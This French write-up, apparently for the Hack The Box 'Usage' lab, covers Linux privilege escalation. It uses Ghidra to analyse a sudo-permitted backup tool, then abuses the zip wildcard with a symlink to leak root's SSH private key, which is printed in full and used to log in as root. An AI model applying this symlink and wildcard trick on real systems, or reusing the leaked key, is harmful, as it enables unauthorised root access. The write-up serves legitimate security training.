---
icon: terminal
---

# Sudo (binaire de sauvegarde / lien symbolique) - Élévation de privilèges Linux

### Exploitation du binaire sudoers :

En exécutant la commande `sudo -l` en tant qu’utilisateur `xander`, on découvre la possibilité d’exécuter le binaire `usage_management` avec trois options :

1. _`Project Backup`_
2. _`Backup MySQL data`_
3. _`Reset admin password`_

<figure><img src="../../.gitbook/assets/image (1121).png" alt=""><figcaption></figcaption></figure>

En sélectionnant la première option ("Project Backup"), le programme crée un fichier `.zip` avec un backup en tant qu’utilisateur `root`.

<figure><img src="../../.gitbook/assets/image (1122).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1123).png" alt=""><figcaption></figcaption></figure>

### Binary Analysis (GHIDRA)

{% embed url="https://github.com/NationalSecurityAgency/ghidra" %}

Installez et exécutez GHIDRA pour analyser le binaire :

```bash
cd /opt
mkdir ghydra
cd !$
mv /home/jordan/Desktop/htb/Usage/exploits/ghidra_11.2.1_PUBLIC_20241105.zip .
unzip ghidra_11.2.1_PUBLIC_20241105.zip
./ghidraRun &> /dev/null & disown
```

<figure><img src="../../.gitbook/assets/image (1124).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1125).png" alt=""><figcaption></figcaption></figure>

* Dans la fonction de `Project Backup`, on observe que cette fonctionnalité compresse le contenu de `/var/www/html` dans un fichier `project.zip` avec les droits root.

<figure><img src="../../.gitbook/assets/image (1126).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://book.hacktricks.xyz/linux-hardening/privilege-escalation/wildcards-spare-tricks?source=post_page-----16397895490f--------------------------------" %}

**Création d’un lien symbolique pour accéder à la clé SSH root** : Pour exploiter cette fonctionnalité, créez un lien symbolique vers la clé SSH root dans le répertoire `html`

```bash
cd /var/www/html
touch @id_rsa
ln -s /root/.ssh/id_rsa id_rsa
```

<figure><img src="../../.gitbook/assets/image (1127).png" alt=""><figcaption></figcaption></figure>

**Exécution du script en tant qu’utilisateur root** :

* Lancez le script `usage_management` :

<figure><img src="../../.gitbook/assets/image (1128).png" alt=""><figcaption></figcaption></figure>

* Dans le fichier `project.zip`, récupérez la clé privée root (`id_rsa`).

<figure><img src="../../.gitbook/assets/image (1130).png" alt=""><figcaption></figcaption></figure>

```
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW 
QyNTUxOQAAACC20mOr6LAHUMxon+edz07Q7B9rH01mXhQyxpqjIa6g3QAAAJAfwyJCH8Mi 
QgAAAAtzc2gtZWQyNTUxOQAAACC20mOr6LAHUMxon+edz07Q7B9rH01mXhQyxpqjIa6g3Q
AAAEC63P+5DvKwuQtE4YOD4IEeqfSPszxqIL1Wx1IT31xsmrbSY6vosAdQzGif553PTtDs
H2sfTWZeFDLGmqMhrqDdAAAACnJvb3RAdXNhZ2UBAgM=
-----END OPENSSH PRIVATE KEY-----
```

**Connexion SSH avec la clé root** :

* Utilisez la clé pour vous connecter en tant que root :

```bash
ssh -i id_rsa root@10.10.11.18
```

<figure><img src="../../.gitbook/assets/image (1131).png" alt=""><figcaption></figcaption></figure>
